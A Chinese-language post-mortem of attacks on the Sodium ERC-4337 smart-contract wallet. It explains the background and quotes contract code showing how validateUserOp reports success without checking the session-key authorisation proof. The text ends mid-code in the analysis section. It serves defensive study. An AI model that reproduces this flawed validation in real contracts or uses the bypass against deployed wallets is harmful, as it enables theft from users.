# Sodium 全景复盘：一个 ERC-4337 智能合约钱包是如何在验证阶段失守被连续攻击的

## 目录

- [Sodium 全景复盘：一个 ERC-4337 智能合约钱包是如何在验证阶段失守被连续攻击的](#sodium-全景复盘一个-erc-4337-智能合约钱包是如何在验证阶段失守被连续攻击的)
  - [目录](#目录)
  - [1. 引言](#1-引言)
  - [2. 背景：ERC-4337 与 Sodium](#2-背景erc-4337-与-sodium)
    - [2.1 Sodium 的前世今生](#21-sodium-的前世今生)
    - [2.2 UserOperation](#22-useroperation)
    - [2.3 Bundler](#23-bundler)
    - [2.4 EntryPoint 与验证阶段](#24-entrypoint-与验证阶段)
    - [2.5 Paymaster](#25-paymaster)
    - [2.6 Sodium 的签名、会话密钥与 \_authProof](#26-sodium-的签名会话密钥与-_authproof)
    - [2.7 MPC 签名与链上授权验证](#27-mpc-签名与链上授权验证)
  - [3. 漏洞分析](#3-漏洞分析)
    - [3.1 正常情况下应该发生什么](#31-正常情况下应该发生什么)
      - [3.1.1 UserOperation 的生命周期](#311-useroperation-的生命周期)
      - [3.1.2 新增会话密钥需要满足的两类验证](#312-新增会话密钥需要满足的两类验证)
    - [3.2 关键代码](#32-关键代码)
      - [3.2.1 UserOperation 验证入口](#321-useroperation-验证入口)
      - [3.2.2 checkValidSodiumSignature验证了什么](#322-checkvalidsodiumsignature验证了什么)
      - [3.2.3 executeWithSodiumAuthSession分支的验证条件](#323-executewithsodiumauthsession分支的验证条件)
      - [3.2.4 \_authProof不在 UserOperation 验证链路](#324-_authproof不在-useroperation-验证链路)
    - [3.3 漏洞根因](#33-漏洞根因)
    - [3.4 为什么攻击者可以绕过正常权限](#34-为什么攻击者可以绕过正常权限)
    - [3.5 从代码漏洞到可利用条件](#35-从代码漏洞到可利用条件)
  - [4. 本地 fork PoC 复现](#4-本地-fork-poc-复现)
    - [4.1 PoC 复现目标与环境](#41-poc-复现目标与环境)
    - [4.2 构造恶意 ERC-1271 signer](#42-构造恶意-erc-1271-signer)
    - [4.3 构造恶意 UserOperation](#43-构造恶意-useroperation)
    - [4.4 验证绕过与 EntryPoint 结算](#44-验证绕过与-entrypoint-结算)
    - [4.5 PoC 关键断言和运行结果](#45-poc-关键断言和运行结果)
    - [4.6 对照测试：无效签名触发 AA24](#46-对照测试无效签名触发-aa24)
  - [5. 真实攻击事件](#5-真实攻击事件)
    - [5.1 2026-07-12 gas 押金批量洗劫](#51-2026-07-12-gas-押金批量洗劫)
      - [5.1.1 攻击前提](#511-攻击前提)
      - [5.1.2 攻击合约 A / B](#512-攻击合约-a--b)
      - [5.1.3 真实 UserOperation 构造](#513-真实-useroperation-构造)
      - [5.1.4 签名与验证绕过](#514-签名与验证绕过)
      - [5.1.5 EntryPoint prefund 与 gas 结算](#515-entrypoint-prefund-与-gas-结算)
      - [5.1.6 业务执行失败但资产仍流出](#516-业务执行失败但资产仍流出)
      - [5.1.7 完整链上攻击链](#517-完整链上攻击链)
      - [5.1.8 攻击规模与经济结果](#518-攻击规模与经济结果)
    - [5.2 2026-07-13 Lumi Finance 无限授权搬空](#52-2026-07-13-lumi-finance-无限授权搬空)
      - [5.2.1 第一步：验证阶段落地无限授权](#521-第一步验证阶段落地无限授权)
      - [5.2.2 第二步：独立交易 transferFrom 搬空](#522-第二步独立交易-transferfrom-搬空)
    - [5.3 一个月的跟风攻击](#53-一个月的跟风攻击)
    - [5.4 经济结局](#54-经济结局)
  - [6. 为什么漏洞至今没有被修复](#6-为什么漏洞至今没有被修复)
  - [7. 反思](#7-反思)
  - [附录：关键链上/代码索引](#附录关键链上代码索引)
    - [链上地址与交易](#链上地址与交易)
    - [官方链下材料](#官方链下材料)
    - [本地附件](#本地附件)

---


## 1. 引言

过去几年，账户抽象（Account Abstraction，ERC-4337）被寄予厚望：去掉私钥、用 MPC、ZK 或生物识别做“更好的钱包”，让普通用户不用再担心助记词丢失。但账户抽象也带来了一个经常被低估的攻击面——**验证阶段本身**。ERC-4337 允许每个钱包自行判断“这笔操作到底该不该被信任”，即 `validateUserOp` 的逻辑由钱包自己定义；ERC-4337 本身不关心验证阶段如何实现，只关心返回的验证结果。

因此如果某个钱包的验证逻辑写错了，ERC-4337 中围绕“先扣费后执行、批准即生效、失败不退款”用于保障 Bundler 利益的经济机制，都会反过来变成攻击。

本文完整复盘 Arbitrum 上的 MPC 智能合约钱包 **Sodium** 在 2026 年 7 月至 8 月发生的一系列真实链上攻击：一次性从 300 个钱包卷走 11.76 ETH 的 gas 押金洗劫，紧接着次日针对 Lumi Finance 用户的无限授权搬空，以及之后持续一个月的“抄作业”式跟风攻击。下文先交代 Sodium 从黑客松到关闭注册的产品史，再说明 ERC-4337 与 Sodium 的认证架构，然后依次拆解代码漏洞、本地 fork PoC 复现和真实事件，最后讨论这一问题对 AA 钱包生态的普遍意义。

## 2. 背景：ERC-4337 与 Sodium

### 2.1 Sodium 的前世今生

Sodium 不是 MetaMask 那种面向所有链上用户的通用钱包。它是香港工作室 **Ticker Logic Co., Ltd.**（对外也称 Ticker Logic Studio）为自己的链游 **Lumiterra** 和链上金融协议 **Lumi Finance** 做的账户抽象钱包：玩家用 Google 或已有的 Web3 钱包登录，不必保管助记词，链上会为每人部署一份智能合约账户。所谓账户抽象，就是把“谁有权动这笔钱”写成合约逻辑，而不是绑死在一把 EOA 私钥上；Sodium 选用的实现标准是 ERC-4337。工作室对外宣传的安全卖点是多方计算（Multi-Party Computation，MPC）：私钥被拆成多份、由多方各自持有，签名时协作产出，完整私钥从不在单点出现。链上真正负责核验这份授权的，是后文会讲到的 `SodiumAuth` 合约。

产品出现得比链上合约更早。npm 上的 `@0xsodium/wallet-contracts` 在 2022 年 11 月 25 日首次发布，`@0xsodium/wallet` 在同年 12 月 27 日跟上，2023 年 2 月 22 日发到 `1.0.0`。2023 年 6 月 25 日至 7 月 7 日，Mask Network 等主办的 ETHShanghai 黑客松期间，同一工作室交出了两件配套作品：Developer Tools 赛道第一名是 Sodium Wallet，游戏赛道第一名是 Lumiterra。同年 7 月 12 日，合约包停在 `0.0.8-beta`；7 月 17 日官方 Medium 把产品定位写成“面向元宇宙的下一代钱包”：ERC-4337、MPC、类似 Web2 的登录、智能合约代管账户。7 月 21 日各媒体盘点获奖名单时，Sodium 已经作为“给 dApp 提供钱包即服务”的项目被公开点名。

链上开张是同一天完成的。2023 年 10 月 21 日 12:28 UTC，Arbiscan 标记为 **Lumi Finance: Deployer** 的地址 `lumiterra.eth`（`0x0f369f61983cb0c4a432E4A81aAAA24F2D48Be45`）连续调用 Safe 团队维护的公共 CREATE2 工厂，把 Sodium 的核心合约部署到 Arbitrum One 的固定地址上：逻辑实现合约（12:28:08）、用户钱包工厂 Factory（12:28:13，[0x5Eb4bcAEB78a7a765FA3F7285eE6B3E08CCB2c09](https://arbiscan.io/address/0x5Eb4bcAEB78a7a765FA3F7285eE6B3E08CCB2c09)）、负责核验 MPC 授权证明的 `SodiumAuth`（12:28:34，[0x8987ECEa30337FD2ebC5A07Da0cc6EFFCc051BE6](https://arbiscan.io/address/0x8987ECEa30337FD2ebC5A07Da0cc6EFFCc051BE6)）。Factory 的所有权随即转到这个部署者地址。约两个半小时后，第一份用户钱包代理出现在区块 `142627831`（[创建交易](https://arbiscan.io/tx/0x92387e217773ead08382728d709f8359980cdd2bf19aeba7530b32ee33525305)）。此后所有经官方 SDK 开户的账户都调用这一份 Factory；差异只在每个用户的 salt，因此地址各不相同，模具只有一个。

大批用户是跟着游戏来的。2023 年 12 月 18 日，Lumiterra 宣布将于当周五（12 月 22 日）10:30 UTC+8 开主网 Beta 一测。社区教程写得很直白：Sodium 是 Lumiterra 团队自己做的 AA 钱包，打开 [wallet.sodiums.org](https://wallet.sodiums.org/) 用 Google 或 MetaMask 注册，再把 Arbitrum 上的 USDT 打进这个合约地址，才能进 Sosotribe、买部落、打游戏。链上数字与这条增长曲线对齐。按 EntryPoint 的 `AccountDeployed` 事件、过滤上述 Factory，Arbitrum 上一共出现 **8,837** 个 Sodium 钱包：2023 年 10–11 月还只有 32 个；12 月一个月就新增约 3,450 个；2024 年一季度再增约 3,220 个；二季度仍有约 1,931 个。到 2024 年 6 月底，累计已达约 8,633 个，占最终总量的 97.7%。这也解释了后文 7 月 13 日事件为什么会被外界叫成“Lumi Finance 被盗”——被搬走的 LUA / LUAUSD 集中在这批游戏与 DeFi 用户的 Sodium 账户里，漏洞代码在钱包，不在 Lumi 的资金池。

公开注册随后随游戏迁链而实质结束。2024 年 6 月 11 日，官方 SDK `@0xsodium/wallet` 发完最后一个版本 `v1.49.0`，此后再无更新。6 月 18 日前后，Ticker Logic 宣布 Lumiterra 从 Arbitrum 迁到 Ronin，7 月在 Ronin 开封闭测试，游戏内主钱包改为 Ronin Wallet。Sodium 的新开户随之断崖：2024 年三季度只剩 201 个新钱包，8–9 月合计 18 个，2024 年 9 月 22 日之后到攻击发生前，整条链上仅再出现 3 笔零星部署（2025 年 5 月、6 月各 1 笔，最后一笔在 2026 年 1 月 25 日 18:59 UTC，[交易](https://arbiscan.io/tx/0x53f5ea8bf69d087b253092888e087ee9da5ad4a240d3455d2f8354c0af09ad2e)）。2026 年 7 月 12 日攻击之后，同一 Factory 的新钱包部署为 **0**。登录页 [wallet.sodiums.org](https://wallet.sodiums.org/) 仍挂着 Google / Web3 登录，但已经不是 Lumiterra 的主入口；从链上开户记录看，面向新用户的注册在迁链后就关掉了。关掉的是增量，不是存量：那 8,837 个已经部署的代理在创建时一次性写死实现合约地址，官方没有批量升级能力，漏洞版本因此一直留在链上。

需要单独说清的一点是：后文分析的签名验证缺陷，从 2023 年 10 月 21 日第一份实现合约上链起就在字节码里。链上两份被用户实际使用的逻辑合约（8,626 个钱包指向 `0xb5bc46df04dee31d219e7664122e29eed9506b8b`，211 个指向 `0x46516e846ccba95fefc8da6a3cbab875367e5c46`）不是“旧洞 + 新补丁”，而是同一份漏洞源码的两次编译。产品活跃期大约是 2023 年 12 月至 2024 年 6 月；迁链之后钱包被冷落，但用户留在 EntryPoint 里的 gas 押金和账户里的 Lumi 资产没有自动消失。2026 年 7 月的连续攻击打的就是这批被留下的存量，细节见第 5 章。

时间线可以收成下表：

| 时间 | 事件 |
| --- | --- |
| 2022-11-25 | `@0xsodium/wallet-contracts` 首次发布 |
| 2022-12-27 | `@0xsodium/wallet` 首次发布 |
| 2023-02-22 | SDK 发到 `1.0.0` |
| 2023-06-25 ~ 07-07 | ETHShanghai 黑客松；Sodium Wallet、Lumiterra 分获工具与游戏赛道第一名 |
| 2023-07-17 | 官方 Medium 公开 MPC + ERC-4337 产品定位 |
| 2023-10-21 | Arbitrum 上部署实现合约、Factory、`SodiumAuth`；当日出现第一份用户钱包 |
| 2023-12-22 前后 | Lumiterra 主网 Beta 一测，玩家用 Sodium 注册；当月新增约 3,450 个钱包 |
| 2024-01 ~ 06 | 二测、三测、四测带动开户；6 月底累计约 8,633 个钱包 |
| 2024-06-11 | SDK 停在 `v1.49.0` |
| 2024-06-18 前后 | Lumiterra 宣布迁往 Ronin，游戏主钱包改为 Ronin Wallet |
| 2024-09 之后 | Factory 几乎不再创建新钱包；公开注册实质关闭 |
| 2026-01-25 | 该 Factory 最后一笔用户钱包部署 |
| 2026-07-12 ~ 08 | 签名验证绕过被连续利用；攻击后 Factory 新部署为 0，合约未升级 |

### 2.2 UserOperation

`UserOperation` 是一个纯数据结构。在 EntryPoint v0.6 的实际接口中，字段定义如下；gas、Paymaster 数据和签名都属于调用方可提交的数据，账户必须在验证阶段独立判断其授权性：


```solidity
struct UserOperation {
    address sender;
    uint256 nonce;
    bytes initCode;
    bytes callData;
    uint256 callGasLimit;
    uint256 verificationGasLimit;
    uint256 preVerificationGas;
    uint256 maxFeePerGas;
    uint256 maxPriorityFeePerGas;
    bytes paymasterAndData;
    bytes signature;
}
```

### 2.3 Bundler

智能合约账户无法发出普通以太坊交易。`Bundler` 收集用户签好的 `UserOperation`，先垫付真实链上 gas，将其打包成对 `EntryPoint` 的调用，再通过 `EntryPoint` 的结算机制收回 gas 成本和利润。

ERC-4337 设想了一个类似交易池的公共 alt-mempool，Bundler 节点之间可以通过 P2P 协议广播操作。但生产环境几乎没有真正采用这一模式，现实中的 AA 钱包通常把 SDK 的 `eth_sendUserOperation` 请求直接发给固定 Bundler RPC。Sodium 固定使用自己运营的 `https://arbitrum-bundler.sodium.app`；其他项目也常接入 Pimlico、Alchemy Rundler、Stackup、Biconomy 等托管服务。所谓“mempool”往往只是单个 Bundler 的本地队列，而非任何节点都能对等接入的共享池。

### 2.4 EntryPoint 与验证阶段

`EntryPoint` 是 ERC-4337 的核心单例合约，负责模拟、验证、执行并结算 `UserOperation`。Arbitrum 上的 EntryPoint 地址是 [0x5FF137D4b0FDCD49DcA30c7CF57E578a026d2789](https://arbiscan.io/address/0x5FF137D4b0FDCD49DcA30c7CF57E578a026d2789)。

`EntryPoint.handleOps(ops[], beneficiary)` 对调用者身份没有限制，任何 EOA 或合约都可调用，收款地址 `beneficiary` 也由调用者指定。EntryPoint 还维护一份“地址 → 押金余额”的账本：任何人可通过 `depositTo(address)` 为任意地址充值，并通过 `balanceOf(address)` 查询余额。

对每个 `UserOperation`，EntryPoint 会发起两次独立的外部调用：

1. **验证阶段**：调用钱包的 `validateUserOp(userOp, userOpHash, missingAccountFunds)`。钱包自行判断操作是否有效，并在押金不足以覆盖 `requiredPrefund` 时，将差额 `missingAccountFunds` 转给 EntryPoint。
2. **执行阶段**：再次调用钱包，执行 `userOp.callData` 指定的业务逻辑。

两阶段分离是理解本案的关键：**验证阶段一旦通过并完成 gas 预付，转账就已真实发生，不会因执行阶段失败而自动撤销。** 这是 ERC-4337 为保护已垫付 gas 的 Bundler 而设计的结算方式；否则账户可在执行阶段故意 revert 来赖账。

EntryPoint 的账户预付调用顺序直接体现了这一点：它先调用账户的 `validateUserOp`，随后扣减账户 deposit；验证函数内发生的状态写入也处在同一笔交易中，只有后续触发 `AA24` 等全局回滚时才会撤销。


```solidity
uint256 missingAccountFunds = 0;
if (paymaster == address(0)) {
    uint256 bal = balanceOf(sender);
    missingAccountFunds = bal > requiredPrefund ? 0 : requiredPrefund - bal;
}
validationData = IAccount(sender).validateUserOp(
    op, opInfo.userOpHash, missingAccountFunds
);
if (paymaster == address(0)) {
    uint256 deposit = deposits[sender].deposit;
    if (requiredPrefund > deposit) {
        revert FailedOp(opIndex, "AA21 didn't pay prefund");
    }
    deposits[sender].deposit = uint112(deposit - requiredPrefund);
}
```

### 2.5 Paymaster

除 `sender` 自行承担费用外，ERC-4337 允许在 `paymasterAndData` 中指定 `Paymaster`。Paymaster 预先向 EntryPoint 存入押金，验证阶段通过 `validatePaymasterUserOp` 表示愿意代付，结算时从 Paymaster 的押金中扣款。

钱包有时会在 `validateUserOp` 中加入与 Paymaster 协作的准备动作，例如授权代币扣款。Sodium 正是在这里额外加入了 `_approvePaymasterToken`。当 Sodium 在钱包授权有效性尚未成立时错误返回账户验证成功，这一“验证阶段衍生副作用”便成为 Lumi Finance 事件的直接资产出口。

### 2.6 Sodium 的签名、会话密钥与 _authProof

正常发起操作时，Sodium 客户端构造 `UserOperation`、计算 `userOpHash`，再交给当前 signer 签名。这个 signer 可以是钱包用户，也可以是已登记且未过期的会话密钥。

会话密钥相当于把部分签名权限临时交给另一个地址。它主要有三种来源：

1. **客户端新生成的临时 EOA 密钥**：在设备、dApp 或自动化服务中生成一对新私钥和地址，只把地址登记到钱包。这是最典型的会话密钥；
2. **已有的 EOA 地址**：技术上可以把现成 EOA 登记为会话密钥，但它与长期身份共用私钥，权限隔离通常不如临时生成的新密钥；
3. **智能合约钱包地址**：链上 `AddSession.sessionKey` 的类型只是 `address`，Sodium 没有限制它必须是 EOA，并且使用 `SignatureChecker` 兼容 ERC-1271，因此从合约实现看也可以登记多签钱包等合约地址。该地址必须经过正常 `_authProof` 授权，不能由当前调用者临时自选。

ERC-1271 是“智能合约如何验证签名”的标准。EOA 可以通过 ECDSA 从签名恢复地址；智能合约没有一把与合约地址对应的私钥，因此由外部合约调用其 `isValidSignature(hash, signature)`，合约按自己的规则判断是否认可该签名。例如多签钱包可以检查若干签名成员的签名是否达到门限，达到后返回标准约定的有效签名标识 `0x1626ba7e`（ERC-1271 所称 magic value）。ERC-1271 证明的是“这个合约认可该签名”，并不自动证明“这个合约已被当前 Sodium 钱包授权”。

这里所说的“客户端生成会话密钥”不是 Sodium 链上合约生成私钥。检查到的官方 SDK 在构造 UserOperation 时接收外部传入的 `ethers.Signer`，并要求 `AddSession.sessionKey == signer.getAddress()`；具体 signer 可以由更上层 App 新生成，也可以由调用方提供。`executeWithSodiumAuthSession` 最终会把 `AddSession` 中的 `sessionKey`、`sessionUniqueId` 和 `sessionExpires` 写入钱包存储。

新增会话密钥会扩大后续可签名操作的主体，因此必须证明钱包用户确实同意登记这把特定密钥。`_authProof` 就是这项一次性授权凭证。钱包不解析其内部签名，而是将 `_authProof` 和本次 `AddSession` 的 EIP-712 `messageHash` 交给独立的 `SodiumAuth` 合约：


```solidity
interface ISodiumAuth {
    function verifyProof(
        bytes32 messageHash,
        bytes calldata proof
    ) external view returns (bool currentOperators);
}
```

proof 绑定 `sessionKey`、`sessionUniqueId` 与 `sessionExpires`；替换任一字段都会改变 `messageHash`，原 proof 不再适用。链上代码通过以下函数完成绑定和校验：


```solidity
function validateAddSessionProof(
    AddSession calldata _addSession,
    bytes calldata _authProof
) public view {
    require(_addSession.sessionExpires > block.timestamp, "SMAS05");
    bytes32 dataHash = keccak256(
        abi.encode(_ADD_SESSION_TYPEHASH, _addSession)
    );
    bytes32 messageHash = _hashTypedData(dataHash);
    ISodiumAuth _auth = _readSodiumNetworkAuth();
    _auth.verifyProof(messageHash, _authProof);
}
```


### 2.7 MPC 签名与链上授权验证

要理解 Sodium 所称的 MPC 认证，需要先区分链下签名流程与链上授权验证两层。官方 [Sodium Network 文档](https://sodiums.gitbook.io/sodium-documentation/overview/sodium-network)称，Sodium 使用 MPC/TSS 为验证节点分配签名份额，由 `sodiumheat` 生成 EIP-712 签名份额，并由 EVM 链上的合约验证 “MPC signatures”；[Key Management 文档](https://sodiums.gitbook.io/sodium-documentation/overview/key-management)也称，新设备登录时会在本地生成会话密钥，并将其公钥提交给 Sodium Network 进行去中心化身份认证和 MPC 签名。因此，本文在描述 Sodium 的业务授权体系时使用官方术语 **MPC 签名**或 **MPC 授权**。

不过，官方术语不能替代对实际合约的描述。本报告通过反编译 `SodiumAuth` 能直接确认的是链上验证层：管理员调用 `transferOperatorship(operators, weights, threshold)` 配置一组 `operator`（链上授权签名方）、各自权重和通过门限，每次更新形成一个 epoch。合约验证的是一组 ECDSA 签名的恢复地址及累计权重；从链上行为看，可以把它理解为“带权多签”。至于这些链上签名是否由官方描述的 MPC/TSS 流程产生，单凭链上代码无法独立证明。

一次新增会话密钥授权的 proof 编码为 `abi.encode(operators, weights, threshold, signatures)`。验证过程如下：

1. 客户端为包含新会话密钥、唯一 ID 和过期时间的 `AddSession` 计算 EIP-712 `messageHash`；
2. Sodium Network 的链下 MPC 认证流程为该哈希生成授权签名；在提交给合约的 proof 中表现为 operator 对同一哈希的 ECDSA 签名；
3. 客户端将 operator 列表、权重、门限和签名打包为 `_authProof`；
4. `SodiumAuth.verifyProof` 解码 proof，对每份签名执行 `ecrecover`，确认恢复地址属于对应 epoch 的 operator 集合，并累计其权重；
5. 累计权重达到门限，proof 才被接受；空 proof、编码错误、未登记 operator、签名不匹配或权重不足都会失败。

链上 `SodiumAuth.verifyProof` 的实现（由字节码反编译还原）如下：

```solidity
function verifyProof(bytes32 messageHash, bytes calldata proof) external view returns (bool) {
    (address[] memory operators, uint256[] memory weights, uint256 threshold, bytes[] memory signatures)
        = abi.decode(proof, (address[], uint256[], uint256, bytes[]));

    bytes32 operatorsHash = keccak256(abi.encode(operators));
    require(epochForHash[operatorsHash] != 0, "InvalidOperators");
    require(currentEpoch - epochForHash[operatorsHash] < 16, "InvalidOperators");

    uint256 weightSum;
    uint256 opIdx;
    for (uint256 i = 0; i < signatures.length; i++) {
        address signer = ecrecover(messageHash, /* v, r, s 从 signatures[i] 解出 */);
        require(operators[opIdx] == signer, "MalformedSigners");
        weightSum += weights[opIdx];
        opIdx++;
        if (weightSum >= threshold) {
            return currentEpoch == epochForHash[operatorsHash];
        }
    }
    revert LowSignaturesWeight();
}
```

因此，用官方业务术语表达，特定 `AddSession` 必须获得 Sodium Network 的 **MPC 签名授权**；用链上可验证的实现术语表达，则是 `_authProof` 中有效 operator 签名的累计权重必须达到门限。链上代码无法证明这些 operator 在链下如何认证用户、由哪些实体运营，或它们是否以真正的 MPC 协议生成签名；这些属于官方文档所描述但本次链上审计无法独立验证的链下系统行为。

从账户侧看，新增会话密钥的正常业务入口确实会先校验 proof，再写入 session；问题不在这一业务函数缺少校验，而在于它没有在此前的 `validateUserOp` 阶段执行：


```solidity
function executeWithSodiumAuthSession(
    AddSession calldata _addSession,
    bytes calldata _authProof,
    Transaction[] calldata _txs
) external {
    _requireFromEntryPoint();
    validateAddSessionProof(_addSession, _authProof);

    Session memory session = Session({
        owner: _addSession.sessionKey,
        uniqueId: _addSession.sessionUniqueId,
        expires: _addSession.sessionExpires
    });
    internalAddOrUpdateSession(session);
    _execute(_txs);
}
```

## 3. 漏洞分析

Sodium 的问题并不是没有验证签名，而是把“签名方认可这笔操作”误当成了“钱包认可这个签名方”。在进入具体代码前，需要先区分这两种不同的有效性。

### 3.1 正常情况下应该发生什么
#### 3.1.1 UserOperation 的生命周期

以一个新增会话密钥操作的UserOperation为例，下图展示了一个UserOperation从客户端生成，到 Bundler 提交、EntryPoint 验证与执行的完整过程：

![正常情况下 UserOperation 的验证执行流程](picture/3.1-正常流程-验证-执行.png)

1. Sodium 客户端构造并签署 `UserOperation`。
2. Sodium 钱包客户端将该`UserOperation`发送给指定 Bundler。
3. Bundler 对操作进行模拟和基础检查；确认它可以被处理后，Bundler 将其打包进交易，并调用 EntryPoint 的 `handleOps()`。
4. EntryPoint 先调用 Sodium 钱包的 `validateUserOp()`；账户返回 `validationData == 0` 后，EntryPoint 将其视为账户验证成功，再进入执行阶段调用 `userOp.callData` 指定的 `executeWithSodiumAuthSession`。
5. `executeWithSodiumAuthSession` 验证 `_authProof`，并在证明有效时将新的会话密钥写入账户存储。此后，该会话密钥才能在有效期和权限范围内签发新的 `UserOperation`。

Bundler 负责提交，EntryPoint 负责协调验证、执行与结算，但“该不该信任这笔操作”最终由 Sodium 自己的验证逻辑决定。

#### 3.1.2 新增会话密钥需要满足的两类验证

对 Sodium 而言，新增 `sessionKey` 的 UserOperation 同时也是该密钥参与签署的第一笔操作。账户在返回 `validationData == 0` 之前，必须同时确认两类相互独立的有效性：
![如何验证新增会话密钥](picture/3.1.2.png)

1. **签名有效性。** UserOperation 签名证明签名方认可当前操作且内容未被篡改，`signer == sessionKey` 则把该认可绑定到待新增的密钥。对于由合约自行定义验证规则的签名，其“有效”具体能证明什么，还取决于该合约的验证策略，后文结合代码说明。
2. **钱包授权有效性。** 钱包用户或其信任的授权体系必须同意新增该 `sessionKey`。`validateAddSessionProof` 将 `sessionKey`、`sessionUniqueId` 和 `sessionExpires` 绑定进 `messageHash`，`SodiumAuth.verifyProof` 再核对 operator 签名及其权重门限，从而确认钱包对这次具体授权的认可（详见 2.7）。

二者不能互相替代。待新增密钥可以认可自己构造的 UserOperation，但这不代表钱包已经同意授予它权限；完整验证必须同时确认新密钥对本次操作的认可，以及钱包既有授权体系对新增该密钥的批准。

对 Biconomy、ZeroDev Kernel、Modular Account v1、v2 与 Nexus + SmartSession 的链上实现进行核验后发现，虽然它们的架构不同，但新增会话密钥时都遵循两个共同原则：批准必须来自钱包已有 owner 或其他可信授权根，并绑定本次变更的具体内容；决定账户是否认可 UserOperation 的授权检查，必须在返回 `validationData == 0` 之前完成（详见[AA钱包分析](aa-wallets/aa_wallets_session_key_correct_implementations.md)）。

对 Sodium 而言，这两个原则约束的正是上述第二项——钱包授权验证。第一项所证明的新密钥控制关系不能替代这项授权；若将授权验证推迟到业务执行阶段，账户就可能在钱包尚未同意新增该密钥时被判定为验证成功。

### 3.2 关键代码
![错误的验证](picture/3.2-关键代码.png)

对应 3.1.2 中的两类验证，需要先区分各段代码的局部职责，以及 `_validateSignature` 对这些检查的组合职责：

- `checkValidSodiumSignature` 及其调用的 `SignatureChecker.isValidSignatureNow` 负责**签名有效性**：确认指定的 EOA 或 ERC-1271 合约是否认可当前 UserOperation 哈希。该函数正确完成了这一局部职责；
- `sessionKey == signer` 负责**字段绑定**：确认待新增的 `sessionKey` 与签名侧确认的 `signer` 是同一地址。该比较本身也是正确的；
- `validateAddSessionProof` 对 `_authProof` 的检查负责**钱包授权有效性**：确认 operator 门限体系是否同意把这个 `sessionKey` 授权给钱包。它在被调用时执行了这项检查；
- `_validateSignature` 负责综合必要条件并返回最终的账户验证结果。返回 `0` 表示**账户验证成功**，这个结论本应建立在签名有效性、字段绑定和钱包授权有效性全部成立的基础上。

因此，漏洞不在于上述某个签名原语或字段比较实现错误，而是验证流程的组合与阶段安排错误：Sodium 在账户验证阶段完成了签名有效性检查和字段绑定，却没有纳入真正负责钱包授权有效性的 `_authProof` 检查，仍然由 `_validateSignature` 返回了账户验证成功。下面从 UserOperation 的验证入口开始，逐段说明各部分如何完成自己的局部职责，以及组合关系在哪里失效。

#### 3.2.1 UserOperation 验证入口
![UserOperation 验证入口](picture/3.2.1.png)
EntryPoint 调用钱包的 `validateUserOp`。从 ERC-4337 接口看，账户是否认可该 UserOperation 由 `_validateSignature` 返回的 `validationData` 表示：返回 `0` 表示账户验证成功；返回 `1` 表示账户验证未通过，EntryPoint 会按签名错误处理。

```solidity
function validateUserOp(
    UserOperation calldata userOp,
    bytes32 userOpHash,
    uint256 missingAccountFunds
) external virtual override returns (uint256 validationData) {
    _requireFromEntryPoint();
    validationData = _validateSignature(userOp, userOpHash);
    _validateNonce(userOp.nonce);
    _payPrefund(missingAccountFunds);
    _approvePaymasterToken(userOp);
}
```

`_validateSignature` 先解析 `methodId`，再把 `userOp.signature` 交给 `checkValidSodiumSignature` 完成签名有效性检查；若后者返回 `valid == false`，整笔 UserOperation 在此失败。签名有效性成立后，函数继续按 `methodId` 执行业务授权分支，并最终给出账户验证结果。本文关注的是 `executeWithSodiumAuthSession` 分支是否在返回 `validationData == 0`（账户验证成功）前完成了钱包授权有效性检查。

```solidity
function _validateSignature(
    UserOperation calldata userOp,
    bytes32 userOpHash
) internal override returns (uint256 validationData) {
    if (userOp.callData.length < 4 || userOp.signature.length < 22) {
        return 1;
    }
    bytes4 methodId = bytes4(userOp.callData[0:4]);
    bytes32 ethHash = ECDSA.toEthSignedMessageHash(userOpHash);

    address signer;
    bool valid;
    (valid, signer, ) = checkValidSodiumSignature(
        ethHash,
        userOp.signature
    );

    if (!valid) {
        return 1;
    }
    // 随后按 methodId 进入 executeWithSodiumAuthSession 等分支
```

#### 3.2.2 checkValidSodiumSignature验证了什么
![checkValidSodiumSignature](picture/3.2.2.png)

`_validateSignature` 将当前 UserOperation 的 `ethHash` 和完整的 `userOp.signature` 传给 `checkValidSodiumSignature`。后者首先读取 `_signature` 的第一个字节作为 `sigType`，再按照该类型解析余下字段：

- `sigType == 0x01`：直接签名，编码为 `{0x01}{signer}{signatureBytes}`；
- `sigType == 0x02`：委托签名，编码为 `{0x02}{abi.encode(trustee, signer, delegateExpires, signature, delegateproof)}`；
- 其他值：不属于支持的签名格式，返回 `valid == false`。

这里的 `_signature` 是 UserOperation 携带的完整签名封装。`sigType` 决定如何解释封装中的剩余字节；`signer` 是函数最终返回给 `_validateSignature` 的授权主体。两种格式的区别在于：`0x01` 中 `signer` 直接签署当前 UserOperation，`0x02` 中 `signer` 授权 `trustee`，再由 `trustee` 签署当前 UserOperation。

```solidity
function checkValidSodiumSignature(
    bytes32 _hash,
    bytes calldata _signature
) public view returns (bool valid, address signer, address trustee) {
    bytes1 sigType = bytes1(_signature[:1]);

    // {0x01}{signer}{signature}
    if (sigType == 0x01) {
        bytes memory addressBytes = _signature[1:21];
        bytes memory signatureBytes = _signature[21:];
        assembly {
            signer := mload(add(addressBytes, 20))
        }
        valid = SignatureChecker.isValidSignatureNow(
            signer,
            _hash,
            signatureBytes
        );

    // {0x02}{trustee}{signer}{delegateExpires}{signature}{delegateproof}
    } else if (sigType == 0x02) {
        uint64 delegateExpires;
        bytes memory signature;
        bytes memory delegateproof;

        (trustee, signer, delegateExpires, signature, delegateproof) =
            abi.decode(
                _signature[1:],
                (address, address, uint64, bytes, bytes)
            );

        // 省略有效期检查和两项签名验证
    } else {
        valid = false;
    }
}
```

在 `0x01` 路径中，`signer` 地址和 `signatureBytes` 都取自完整的 `_signature`：

```text
_signature
├── sigType          _signature[0]      = 0x01
├── signer           _signature[1:21]
└── signatureBytes   _signature[21:]
```

合约随后调用 `SignatureChecker.isValidSignatureNow(signer, _hash, signatureBytes)`，检查指定的 `signer` 是否认可当前 UserOperation 哈希。此处从 `_signature` 中读取 `signer` 只是确定“要验证哪个地址”，并不证明 Sodium 钱包已经信任或授权该地址。

`SignatureChecker.isValidSignatureNow` 的第一个参数虽然也命名为 `signer`，但更准确地说，它是本次签名验证的**目标地址**。该目标地址可以是 EOA，也可以是 ERC-1271 合约：

```solidity
function isValidSignatureNow(
    address signer,
    bytes32 hash,
    bytes memory signature
) internal view returns (bool) {
    (address recovered, ECDSA.RecoverError error) =
        ECDSA.tryRecover(hash, signature);

    if (error == ECDSA.RecoverError.NoError && recovered == signer) {
        return true;
    }

    (bool success, bytes memory result) = signer.staticcall(
        abi.encodeWithSelector(
            IERC1271.isValidSignature.selector,
            hash,
            signature
        )
    );

    return (
        success &&
        result.length == 32 &&
